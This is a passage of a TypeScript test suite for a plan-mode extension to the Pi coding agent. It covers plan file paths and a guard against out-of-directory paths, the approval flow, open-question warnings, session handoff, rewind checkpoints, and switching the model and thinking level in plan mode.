    writeSettings({ "pi-plan": { plansDir: ".agents/plans/{yyyymm}" } });
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: TMP, isProjectTrusted: () => false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const result = await wd.execute("c1", { title: "Monthly", content: "# Plan" }, undefined, undefined, ctx);
    assert.ok(result);
    const yyyymm = new Date().toISOString().slice(0, 7).replace("-", "");
    assert.ok(result.details?.path?.includes(path.join(".agents", "plans", yyyymm)), `path under monthly subdir: ${result.details?.path}`);
  });

  it("draft refinement accepts a lastPlanPath inside a monthly subdir and rejects one outside the base", async () => {
    writeSettings({ "pi-plan": { plansDir: ".agents/plans/{yyyymm}" } });
    const yyyymm = new Date().toISOString().slice(0, 7).replace("-", "");

    // Write a first plan so lastPlanPath/status are set, then refine — must reuse the monthly path.
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: TMP, isProjectTrusted: () => false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const first = await wd.execute("c1", { title: "Refine Me", content: "# Plan\nv1" }, undefined, undefined, ctx);
    assert.ok(first);
    const refined = await wd.execute("c2", { title: "Refine Me", content: "# Plan\nv2" }, undefined, undefined, ctx);
    assert.ok(refined);
    assert.equal(refined.details?.path, first.details?.path, "draft refinement reuses the same monthly path");
    assert.ok(first.details?.path?.includes(path.join(".agents", "plans", yyyymm)), first.details?.path);

    // A tampered lastPlanPath outside the base must be rejected by the guard.
    const { handlers: h2, toolDefs: t2 } = createFakePi(["read"], { plan: true });
    const ctx2 = fakeCtx({
      hasUI: true, cwd: TMP, isProjectTrusted: () => false,
      sessionManager: {
        getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: true, planThinking: "high", normalThinking: "medium", lastPlanPath: path.join(TMP, "escape.md"), lastPlanTitle: "Refine Me", lastPlanStatus: "draft" } }],
      },
    });
    await h2.session_start?.[0]({ reason: "startup" }, ctx2);
    const wd2 = t2.write_plan;
    assert.ok(wd2);
    await assert.rejects(
      wd2.execute("c3", { title: "Refine Me", content: "# Plan\nv3" }, undefined, undefined, ctx2),
      /outside the configured plans directory/,
    );
  });
});

describe("write_plan lifecycle", () => {
  it("sets planReadyForReview, agent_settled prefills /plan-approve once", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });

    let prefillText = "";
    let notifyCalled = false;
    const ctx = fakeCtx({
      hasUI: true, cwd: TMP,
      getContextUsage: () => ({ percent: 50 }),
      ui: {
        select: async () => "Stay in Plan mode",
        confirm: async () => false, editor: async () => "",
        setStatus: () => {}, setWidget: () => {}, notify: () => { notifyCalled = true; },
        setEditorText: (text: string) => { prefillText = text; },
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const wd = toolDefs.write_plan;
    assert.ok(wd);

    // Write plan
    await wd.execute("c1", { title: "My Plan", content: "# Plan\nDo work." }, undefined, undefined, ctx);
    // Refinement
    await wd.execute("c2", { title: "My Plan", content: "# Plan\nDo more." }, undefined, undefined, ctx);

    const settled = handlers.agent_settled?.[0];
    assert.ok(settled);

    // First agent_settled: should prefill /plan-approve
    prefillText = "";
    notifyCalled = false;
    await settled({}, ctx);
    assert.ok(prefillText.includes("/plan-approve"), "first settled prefills /plan-approve");
    assert.ok(notifyCalled, "first settled sends notification");

    // Second: should NOT prefill (flag consumed)
    prefillText = "";
    notifyCalled = false;
    await settled({}, ctx);
    assert.equal(prefillText, "", "second settled does not prefill");
    assert.ok(!notifyCalled, "second settled does not notify");

    // Write new plan
    await wd.execute("c3", { title: "Another Plan", content: "# Another\nWork." }, undefined, undefined, ctx);

    // Again prefills
    prefillText = "";
    notifyCalled = false;
    await settled({}, ctx);
    assert.ok(prefillText.includes("/plan-approve"), "settled after new plan prefills again");
  });

  it("allows write_plan outside plan mode", async () => {
    const { toolDefs } = createFakePi(["read"], {});
    const wd = toolDefs.write_plan;
    assert.ok(wd);

    // ponytail: write_plan is available in any mode
    const result = await wd.execute("c1", { title: "Test", content: "# Test" }, undefined, undefined, fakeCtx());
    assert.ok(result);
  });

  it("derives title from first '# Heading' when title arg omitted (regression: validation failures in live sessions)", async () => {
    const { toolDefs } = createFakePi(["read"], {});
    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const ctx = fakeCtx({ cwd: TMP });

    // No title arg — model sent only content (3 live failures: 2026-07-12, 2026-08-29)
    const result = await wd.execute("c1", { content: "# Pi 0.84.4 compat\n## Goal\nCheck all packages." }, undefined, undefined, ctx);
    assert.ok(result);
    assert.equal(result.details?.title, "Pi 0.84.4 compat");
    const written = readFileSync(result.details?.path, "utf8");
    assert.match(written, /^# Pi 0.84.4 compat/);

    // Neither title nor heading — falls back to "Plan"
    const r2 = await wd.execute("c2", { content: "Just some notes without a heading." }, undefined, undefined, ctx);
    assert.ok(r2);
    assert.equal(r2.details?.title, "Plan");
  });

  it("directs approval to /plan-approve, not to ask_user_question options", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: TMP });
    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const result = await wd.execute("c1", { title: "My Plan", content: "# Plan\nDo work." }, undefined, undefined, ctx);
    const text = result.content?.[0]?.text ?? "";
    assert.match(text, /\/plan-approve/, "result points approval at /plan-approve");
    assert.doesNotMatch(text, /ask the user to approve, refine, execute/, "result no longer instructs offering approve/execute via a question");
  });
});

describe("open question warning", () => {
  it("includes warning when plan has 'Open Questions' section with a question mark", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: TMP });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const result = await wd.execute("c1", {
      title: "My Plan",
      content: "## Open Questions\n- What is your preferred approach?\n## Next Steps\n...",
    }, undefined, undefined, ctx);
    assert.ok(result);
    const text = result.content?.[0]?.text ?? "";
    assert.ok(text.includes("blocking user-answerable open questions"), "should warn about open questions");
  });

  it("excludes warning when 'Open Questions' section has no question mark", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: TMP });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const result = await wd.execute("c1", {
      title: "My Plan",
      content: "## Open Questions\nNone at this time.\n## Next Steps\n...",
    }, undefined, undefined, ctx);
    assert.ok(result);
    const text = result.content?.[0]?.text ?? "";
    assert.ok(!text.includes("blocking user-answerable open questions"), "should not warn when no questions");
  });

  it("excludes warning when question mark is in a later section, not under 'Open Questions'", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: TMP });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const result = await wd.execute("c1", {
      title: "My Plan",
      content: "## Open Questions\nNone.\n\n## Implementation Details\nShould we use a library?",
    }, undefined, undefined, ctx);
    assert.ok(result);
    const text = result.content?.[0]?.text ?? "";
    // ponytail: the ? in "Should we use a library?" is under a different heading,
    // so hasOpenQuestionWarning must NOT fire.
    assert.ok(!text.includes("blocking user-answerable open questions"), "should not cross section boundaries");
  });

  it("detects question mark in sub-bullets under 'Open Questions'", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: TMP });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const wd = toolDefs.write_plan;
    assert.ok(wd);
    const result = await wd.execute("c1", {
      title: "My Plan",
      content: "## Open Questions\n- Main question?\n  - Sub-question?\n## Next Steps",
    }, undefined, undefined, ctx);
    assert.ok(result);
    const text = result.content?.[0]?.text ?? "";
    assert.ok(text.includes("ask_user_question"), "should detect questions in sub-items");
  });
});

describe("execution handoff", () => {
  it("current-session execution through /plan-approve command", async () => {
    const { commands, sentMessages, toolDefs, handlers } = createFakePi(["read"], { plan: true });

    const ctx = fakeCtx({ hasUI: true, cwd: TMP, getContextUsage: () => ({ percent: 50 }) });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Plan", content: "# Plan\nWork." }, undefined, undefined, ctx);

    const approve = commands["plan-approve"];
    assert.ok(approve, "/plan-approve registered");

    await approve.handler("current", ctx);

    assert.equal(sentMessages.length, 1);
    assert.ok(sentMessages[0].content?.includes("Execute the approved plan"));
    assert.equal(sentMessages[0].options?.deliverAs, "followUp");
  });

  it("fresh-session execution through /plan-approve new command", async () => {
    const { commands, sentMessages, toolDefs, handlers } = createFakePi(["read"], { plan: true });

    let newSessionCalled = false;
    const ctx = fakeCtx({
      hasUI: true, cwd: TMP,
      getContextUsage: () => ({ percent: 60 }),
      newSession: async (options: any) => {
        newSessionCalled = true;
        await options.setup({ appendCustomEntry: () => {} });
        await options.withSession({ sendUserMessage: async (text: string) => { sentMessages.push({ content: text }); } });
        return { cancelled: false };
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Plan", content: "# Plan\nWork." }, undefined, undefined, ctx);

    const approve = commands["plan-approve"];
    assert.ok(approve, "/plan-approve registered");

    await approve.handler("new", ctx);

    assert.ok(newSessionCalled, "newSession was called");
    assert.ok(sentMessages.length >= 1, "sent at least one message");
  });

  it("fresh-session execution with flow through /plan-approve flow command", async () => {
    const { commands, sentMessages, toolDefs, handlers } = createFakePi(["read"], { plan: true });

    const flowCwd = createGitRepo("pi-plan-flow-");

    let newSessionCalled = false;
    const ctx = fakeCtx({
      hasUI: true, cwd: flowCwd,
      getContextUsage: () => ({ percent: 50 }),
      newSession: async (options: any) => {
        newSessionCalled = true;
        await options.setup({ appendCustomEntry: () => {} });
        await options.withSession({ sendUserMessage: async (text: string) => { sentMessages.push({ content: text }); } });
        return { cancelled: false };
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Plan", content: "# Plan\nWork." }, undefined, undefined, ctx);

    const approve = commands["plan-approve"];
    assert.ok(approve, "/plan-approve registered");

    await approve.handler("flow", ctx);

    assert.ok(newSessionCalled, "newSession was called");
    assert.ok(sentMessages.length >= 1, "sent at least one message");
  });

  it("rolls back flow state when fresh-session handoff throws", async () => {
    const { commands, entries, toolDefs, handlers } = createFakePi(["read"], { plan: true });
    const flowCwd = createGitRepo("pi-plan-flow-error-");
    const ctx = fakeCtx({
      cwd: flowCwd,
      newSession: async (options: any) => {
        await options.setup({ appendCustomEntry: (customType: string, data?: any) => entries.push({ customType, data }) });
        throw new Error("handoff failed");
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Plan", content: "# Plan\nWork." }, undefined, undefined, ctx);
    await assert.rejects(commands["plan-approve"].handler("flow", ctx), /handoff failed/);

    assert.ok(entries.some((entry) => entry.data?.flow?.phase === "implement"), "handoff captured new flow state");
    assert.equal(entries.at(-1)?.data?.flow, undefined, "failed handoff restores prior flow state");
  });

  it("calls appendEntry when plan mode is toggled", async () => {
    const { handlers, entries, commands } = createFakePi(["read"], {});

    const ctx = fakeCtx({ hasUI: true, cwd: TMP });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    // Enter plan mode via /plan command
    const planCmd = commands.plan;
    assert.ok(planCmd);
    await planCmd.handler("", ctx);

    const stateEntry = entries.find((e: any) => e.customType === "pi-plan");
    assert.ok(stateEntry, "should persist pi-plan state");
    assert.ok(stateEntry.data.hasOwnProperty("enabled"), "state includes enabled field");
  });

  it("switching to an empty branch clears workflow state", async () => {
    const { handlers, commands, entries, toolDefs } = createFakePi(["read"], { plan: true });

    const flowCwd = createGitRepo("pi-plan-branch-");

    const ctx = fakeCtx({
      hasUI: true, cwd: flowCwd,
      getContextUsage: () => ({ percent: 50 }),
      newSession: async (options: any) => {
        // Forward setup's appendCustomEntry to our entries tracker
        await options.setup({ appendCustomEntry: (type: string, data?: any) => entries.push({ customType: type, data }) });
        await options.withSession({ sendUserMessage: async () => {} });
        return { cancelled: false };
      },
    });

    // Start plan mode, write a plan, approve with flow to set workflow
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await toolDefs.write_plan.execute("c1", { title: "Plan", content: "# Plan\nWork." }, undefined, undefined, ctx);
    await commands["plan-approve"].handler("flow", ctx);

    // Confirm flow state was persisted (the last pi-plan entry should have flow)
    const allPlanEntries = entries.filter((e: any) => e.customType === "pi-plan");
    const lastPlanEntry = allPlanEntries[allPlanEntries.length - 1];
    const flowData = lastPlanEntry?.data?.flow;
    assert.ok(flowData, "flow state persisted after execution");

    // Simulate switching to a branch with no pi-plan entry
    const emptyBranchCtx = fakeCtx({
      cwd: flowCwd,
      sessionManager: {
        // No custom entries of type pi-plan
        getBranch: () => [
          { type: "message", message: { role: "user", content: [{ type: "text", text: "hello" }] } },
          { type: "message", message: { role: "assistant", content: [{ type: "text", text: "hi" }] } },
        ],
      },
    });

    const sessionTree = handlers.session_tree?.[0];
    assert.ok(sessionTree, "session_tree handler registered");
    await sessionTree({}, emptyBranchCtx);

    // Check that the latest entry has all state reset (cleared on empty branch)
    const allPlanEntriesAfter = entries.filter((e: any) => e.customType === "pi-plan");
    const lastEntryAfter = allPlanEntriesAfter[allPlanEntriesAfter.length - 1];
    assert.equal(lastEntryAfter.data?.flow, undefined, "flow cleared on empty branch");
    assert.equal(lastEntryAfter.data?.lastPlanPath, undefined, "lastPlanPath cleared on empty branch");
    assert.equal(lastEntryAfter.data?.lastPlanTitle, undefined, "lastPlanTitle cleared on empty branch");
    assert.equal(lastEntryAfter.data?.lastPlanStatus, undefined, "lastPlanStatus cleared on empty branch");
    assert.equal(lastEntryAfter.data?.enabled, false, "planModeEnabled reset on empty branch");
    assert.equal(lastEntryAfter.data?.toolsBeforePlan, undefined, "toolsBeforePlan cleared on empty branch");
  });

  it("restores tools and thinking when leaving a plan-mode branch", async () => {
    const state = createFakePi(["read", "edit"], { plan: false });
    const ctx = fakeCtx();
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const normalThinking = state.thinkingLevel;
    await state.commands.plan.handler("", ctx);
    assert.ok(!state.activeTools.includes("edit"), "plan branch hides mutators");

    await state.handlers.session_tree?.[0]({}, fakeCtx({ sessionManager: { getBranch: () => [] } }));
    assert.ok(state.activeTools.includes("edit"), "empty branch restores baseline tools");
    assert.equal(state.thinkingLevel, normalThinking, "empty branch restores normal thinking");
  });

  it("branch with partial saved entry reconstructs plan tools without inheriting optional state", async () => {
    const { handlers, entries, commands, activeTools } = createFakePi(["read", "ffgrep", "edit"], { plan: false });

    // Set up a module state with meaningful toolsBeforePlan (simulating prior branch)
    const ctx = fakeCtx({ hasUI: true, cwd: TMP });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    // Enter plan mode so toolsBeforePlan gets captured
    await commands.plan.handler("", ctx);

    // Now simulate a branch that has a saved plan entry but with a partial subset of fields
    const partialBranchCtx = fakeCtx({
      cwd: TMP,
      sessionManager: {
        getBranch: () => [
          // Has a custom pi-plan entry but only some fields (no toolsBeforePlan)
          { type: "custom", customType: "pi-plan", data: { enabled: true, lastPlanPath: "/some/path.md", lastPlanTitle: "Some Plan" } } as any,
        ],
      },
    });

    const sessionTree = handlers.session_tree?.[0];
    assert.ok(sessionTree, "session_tree handler registered");
    await sessionTree({}, partialBranchCtx);

    const lastEntry = entries[entries.length - 1];
    assert.equal(lastEntry.data?.enabled, true, "planModeEnabled from saved entry");
    assert.equal(lastEntry.data?.lastPlanPath, "/some/path.md", "lastPlanPath from saved entry");
    assert.deepEqual(lastEntry.data?.toolsBeforePlan, ["read", "ffgrep", "edit", "write_plan", "ask_user_question"], "baseline reconstructed for restoration");
    assert.ok(!activeTools.includes("edit"), "saved plan mode hides mutators");
    assert.equal(lastEntry.data?.lastPlanStatus, undefined, "lastPlanStatus not inherited — absent from saved entry");
    assert.equal(lastEntry.data?.flow, undefined, "flow not inherited — absent from saved entry");
  });
});

describe("handoff", () => {
  it("buildFinalPrompt prepends the parent-session reference", () => {
    assert.equal(buildFinalPrompt("body", undefined), "body");
    const prompt = buildFinalPrompt("body", "/test/session.jsonl");
    assert.match(prompt, /Parent session.*\/test\/session\.jsonl/);
    assert.ok(prompt.endsWith("body"));
  });

  it("requires a goal argument", async () => {
    const { commands } = createFakePi(["read"]);
    const notifies: Array<{ msg: string; level: string }> = [];
    const newSessionCalls: any[] = [];
    const ctx = fakeCtx({
      mode: "tui",
      ui: { notify: (msg: string, level: string) => notifies.push({ msg, level }) },
      newSession: async (options: any) => { newSessionCalls.push(options); return { cancelled: false }; },
    });
    await commands["handoff"].handler("", ctx);
    assert.ok(notifies.some((n) => /Usage: \/handoff/.test(n.msg)), "usage notify shown");
    assert.equal(newSessionCalls.length, 0, "newSession not called without a goal");
  });

  it("rejects non-TUI modes (RPC returns no custom UI)", async () => {
    const { commands } = createFakePi(["read"]);
    const notifies: Array<{ msg: string; level: string }> = [];
    const newSessionCalls: any[] = [];
    const ctx = fakeCtx({
      mode: "rpc",
      hasUI: true,
      ui: { custom: async () => undefined, notify: (msg: string, level: string) => notifies.push({ msg, level }) },
      newSession: async (options: any) => { newSessionCalls.push(options); return { cancelled: false }; },
    });
    await commands["handoff"].handler("do something", ctx);
    assert.ok(notifies.some((n) => /interactive mode/.test(n.msg)), "interactive-mode error shown");
    assert.equal(newSessionCalls.length, 0, "newSession not called in RPC mode");
  });

  it("spawns a parent-linked session with the edited prompt", async () => {
    const { commands } = createFakePi(["read"]);
    const newSessionCalls: any[] = [];
    const editorTexts: string[] = [];
    const ctx = fakeCtx({
      mode: "tui",
      ui: {
        custom: async () => ({ prompt: "## Task\nDo X" }),
        editor: async (_title: string, prefill: string) => prefill,
        notify: () => {},
        setEditorText: (text: string) => editorTexts.push(text),
      },
      sessionManager: {
        getBranch: () => [],
        getSessionFile: () => "/test/session.jsonl",
        getEntries: () => [
          { id: "1", type: "message", message: { role: "user", content: [{ type: "text", text: "hello" }] } },
          { id: "2", type: "message", message: { role: "assistant", content: [{ type: "text", text: "hi there" }] } },
        ],
        getLeafId: () => "2",
      },
      newSession: async (options: any) => {
        newSessionCalls.push(options);
        await options.withSession?.({ ui: { setEditorText: (text: string) => editorTexts.push(text), notify: () => {} } });
        return { cancelled: false };
      },
    });

    await commands["handoff"].handler("finish phase two", ctx);

    assert.equal(newSessionCalls.length, 1, "newSession called once");
    assert.equal(newSessionCalls[0].parentSession, "/test/session.jsonl", "parent session linked");
    assert.ok(editorTexts.some((text) => /Parent session/.test(text) && /Do X/.test(text)), "editor prefilled with parent ref and task");
  });

  it("cancels when the editor prompt is dismissed", async () => {
    const { commands } = createFakePi(["read"]);
    const notifies: Array<{ msg: string; level: string }> = [];
    const newSessionCalls: any[] = [];
    const ctx = fakeCtx({
      mode: "tui",
      ui: {
        custom: async () => ({ prompt: "## Task\nDo X" }),
        editor: async () => undefined,
        notify: (msg: string, level: string) => notifies.push({ msg, level }),
      },
      sessionManager: {
        getBranch: () => [],
        getSessionFile: () => "/test/session.jsonl",
        getEntries: () => [
          { id: "1", type: "message", message: { role: "user", content: [{ type: "text", text: "hello" }] } },
          { id: "2", type: "message", message: { role: "assistant", content: [{ type: "text", text: "hi there" }] } },
        ],
        getLeafId: () => "2",
      },
      newSession: async (options: any) => { newSessionCalls.push(options); return { cancelled: false }; },
    });

    await commands["handoff"].handler("finish phase two", ctx);
    assert.ok(notifies.some((n) => /Handoff cancelled/.test(n.msg)), "cancellation notify shown");
    assert.equal(newSessionCalls.length, 0, "newSession not called on cancel");
  });
});

describe("rewind checkpoints", () => {
  it("captures a normal user turn and restores its conversation prompt", async () => {
    const { commands, entries, handlers } = createFakePi(["read"]);
    const cwd = createGitRepo("pi-plan-command-rewind-");
    const checkpoint = await captureRewindCheckpoint(cwd, "prompt-1", "Restore me", "test-session", "2026-01-01T00:00:00.000Z");
    let editorText = "";
    let navigatedTo = "";
    let cancelled = false;
    const branch = [
      { id: "parent", type: "message", parentId: null, message: { role: "assistant", content: [] } },
      { id: "prompt-1", type: "message", parentId: "parent", message: { role: "user", content: "Restore me" } },
      { id: "checkpoint", type: "custom", customType: "pi-plan-rewind", data: checkpoint },
    ];
    const ctx = fakeCtx({
      cwd,
      ui: {
        select: async (_title: string, options: string[]) => options[0] === "Restore conversation" ? "Restore conversation" : options[0],
        setEditorText: (text: string) => { editorText = text; },
        notify: () => {},
      },
      sessionManager: {
        getBranch: () => branch,
        getLeafEntry: () => branch[1],
        getEntry: (id: string) => branch.find((entry) => entry.id === id),
      },
      navigateTree: async (id: string) => { navigatedTo = id; return { cancelled }; },
    });
    await commands.rewind.handler("", ctx);
    assert.equal(navigatedTo, "parent");
    assert.equal(editorText, "Restore me");
    cancelled = true;
    editorText = "unchanged";
    await commands.rewind.handler("", ctx);
    assert.equal(editorText, "unchanged");

    const assistantStart = { type: "message_start", message: { role: "assistant" } };
    // turn_start fires before the user message is persisted (leaf is still the prior
    // assistant), so it must not capture. No turn_start handler is registered now.
    await handlers.turn_start?.[0]({}, fakeCtx({
      cwd,
      sessionManager: { getBranch: () => [], getLeafEntry: () => branch[1], getSessionId: () => "test-session" },
    }));
    assert.equal(entries.some((entry) => entry.customType === "pi-plan-rewind"), false);
    // message_start(assistant) fires after the user leaf is in the tree, before any
    // edits: capture happens here.
    await handlers.message_start?.[0](assistantStart, fakeCtx({
      cwd,
      sessionManager: { getBranch: () => [], getLeafEntry: () => branch[1], getSessionId: () => "test-session" },
    }));
    assert.ok(entries.some((entry) => entry.customType === "pi-plan-rewind"));
    // A non-user leaf (e.g. toolResult on a continuation turn) must not capture.
    const before = entries.length;
    await handlers.message_start?.[0](assistantStart, fakeCtx({
      cwd,
      sessionManager: { getBranch: () => [], getLeafEntry: () => branch[0], getSessionId: () => "test-session" },
    }));
    assert.equal(entries.length, before);
  });

  it("preflights combined rewind before changing the conversation", async () => {
    const { commands } = createFakePi(["read"]);
    const cwd = createGitRepo("pi-plan-combined-rewind-");
    const checkpoint = await captureRewindCheckpoint(cwd, "prompt-1", "Restore me", "test-session");
    writeFileSync(path.join(cwd, "README.md"), "diverged\n");
    execFileSync("git", ["add", "README.md"], { cwd });
    execFileSync("git", ["commit", "-m", "diverged"], { cwd });
    let navigations = 0;
    let editorText = "unchanged";
    const branch = [
      { id: "parent", type: "message", parentId: null, message: { role: "assistant", content: [] } },
      { id: "prompt-1", type: "message", parentId: "parent", message: { role: "user", content: "Restore me" } },
      { id: "checkpoint", type: "custom", customType: "pi-plan-rewind", data: checkpoint },
    ];
    await commands.rewind.handler("", fakeCtx({
      cwd,
      ui: {
        select: async (_title: string, options: string[]) => options.includes("Restore code") ? "Restore code and conversation" : options[0],
        setEditorText: (text: string) => { editorText = text; },
        notify: () => {},
      },
      sessionManager: { getBranch: () => branch, getEntry: (id: string) => branch.find((entry) => entry.id === id) },
      navigateTree: async () => { navigations++; return { cancelled: false }; },
    }));
    assert.equal(navigations, 0);
    assert.equal(editorText, "unchanged");
  });
});

describe("plan model and thinking (global, plan-mode only)", () => {
  function modelCtx(model: any): any {
    const models = [
      { provider: "test", id: "model-1" },
      { provider: "zai-anthropic", id: "glm-5.3" },
      { provider: "opencode-go", id: "deepseek-v4.1-flash" },
    ];
    return fakeCtx({
      model,
      modelRegistry: {
        getAvailable: () => models,
        refresh: async () => {},
        find: (p: string, i: string) => models.find((m) => m.provider === p && m.id === i),
      },
    });
  }

  function prefsOnDisk(): any {
    return JSON.parse(readFileSync(prefsPath(), "utf8"))["pi-plan"] ?? {};
  }

  it("/plan-model sets the plan model globally without touching the active model in normal mode", async () => {
    cleanPrefs();
    const notices: string[] = [];
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    ctx.ui.notify = (m: string) => notices.push(m);
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    ext.modelSets.length = 0;

    await ext.commands["plan-model"].handler("zai-anthropic/glm-5.3", ctx);
    assert.equal(prefsOnDisk().planModel, "zai-anthropic/glm-5.3", "plan model persisted");
    assert.equal(ext.modelSets.length, 0, "normal mode is untouched");
    assert.ok(notices.some((n) => /applies in plan mode/.test(n)), "explains it applies in plan mode");
  });

  it("entering plan mode switches to the plan model; leaving restores the previous model", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({ version: 3, planModel: "zai-anthropic/glm-5.3", planThinking: "high" }));
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    ext.modelSets.length = 0;
    await ext.commands["plan"].handler("", ctx); // enter plan mode
    const last = ext.modelSets[ext.modelSets.length - 1];
    assert.ok(last && last.provider === "zai-anthropic" && last.id === "glm-5.3", "plan model applied on enter");
    assert.equal(ext.thinkingLevel, "high", "plan thinking applied on enter");

    ext.modelSets.length = 0;
    ctx.model = { provider: "zai-anthropic", id: "glm-5.3" }; // core switched
    await ext.commands["plan"].handler("", ctx); // leave plan mode
    const restored = ext.modelSets[ext.modelSets.length - 1];
    assert.ok(restored && restored.provider === "opencode-go" && restored.id === "deepseek-v4.1-flash",
      "pre-plan model restored on leave");
  });

  it("a model picked while planning is session-temporary (plan config unchanged, restored on leave)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({ version: 3, planModel: "zai-anthropic/glm-5.3" }));
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.commands["plan"].handler("", ctx); // enter plan mode -> glm-5.3
    ctx.model = { provider: "zai-anthropic", id: "glm-5.3" }; // core switched on enter
    ext.modelSets.length = 0;

    // User picks another model with the built-in /model while in plan mode.
    ctx.model = { provider: "test", id: "model-1" };
    await ext.handlers.model_select?.[0]({
      model: { provider: "test", id: "model-1" }, previousModel: { provider: "zai-anthropic", id: "glm-5.3" }, source: "set",
    }, ctx);
    assert.equal(prefsOnDisk().planModel, "zai-anthropic/glm-5.3", "plan config unchanged by an in-plan pick");

    // Leaving restores the pre-plan model, not the temporary pick.
    ext.modelSets.length = 0;
    await ext.commands["plan"].handler("", ctx);
    const restored = ext.modelSets[ext.modelSets.length - 1];
    assert.ok(restored && restored.provider === "opencode-go", "pre-plan model restored on leave");
  });

  it("a model picked in normal mode never changes the plan model", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({ version: 3, planModel: "zai-anthropic/glm-5.3" }));
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await ext.handlers.model_select?.[0]({
      model: { provider: "test", id: "model-1" }, previousModel: { provider: "opencode-go", id: "deepseek-v4.1-flash" }, source: "set",
    }, ctx);
    assert.equal(prefsOnDisk().planModel, "zai-anthropic/glm-5.3", "plan model untouched by a normal-mode pick");
  });

  it("/plan-thinking sets the plan thinking level globally", async () => {
    cleanPrefs();
    const notices: string[] = [];
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    ctx.ui.notify = (m: string) => notices.push(m);
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await ext.commands["plan-thinking"].handler("xhigh", ctx);
    assert.equal(prefsOnDisk().planThinking, "xhigh", "plan thinking persisted");
    assert.ok(notices.some((n) => /applies in plan mode/.test(n)), "explains it applies in plan mode");

    // Entering plan mode applies it; leaving restores the pre-plan level.
    await ext.commands["plan"].handler("", ctx);
    assert.equal(ext.thinkingLevel, "xhigh", "plan thinking applied on enter");
    await ext.commands["plan"].handler("", ctx);
    assert.notEqual(ext.thinkingLevel, "xhigh", "pre-plan thinking restored on leave");
  });

  it("/plan-model clear removes the global plan model and restores in-session", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({ version: 3, planModel: "zai-anthropic/glm-5.3" }));
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.commands["plan"].handler("", ctx); // enter plan mode -> glm-5.3
    ctx.model = { provider: "zai-anthropic", id: "glm-5.3" };

    ext.modelSets.length = 0;
    await ext.commands["plan-model"].handler("clear", ctx);
    assert.equal(prefsOnDisk().planModel, undefined, "plan model cleared");
    const restored = ext.modelSets[ext.modelSets.length - 1];
    assert.ok(restored && restored.provider === "opencode-go", "pre-plan model restored on clear");
  });

  it("plan model set while plan mode is active applies immediately", async () => {
    cleanPrefs();
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.commands["plan"].handler("", ctx); // enter plan mode (no plan model yet)
    ext.modelSets.length = 0;

    await ext.commands["plan-model"].handler("zai-anthropic/glm-5.3", ctx);
    const last = ext.modelSets[ext.modelSets.length - 1];
    assert.ok(last && last.provider === "zai-anthropic", "applied immediately while planning");
  });

  it("plan-mode starts with --plan apply the plan config; normal starts stay stock Pi", async () => {
    cleanPrefs();
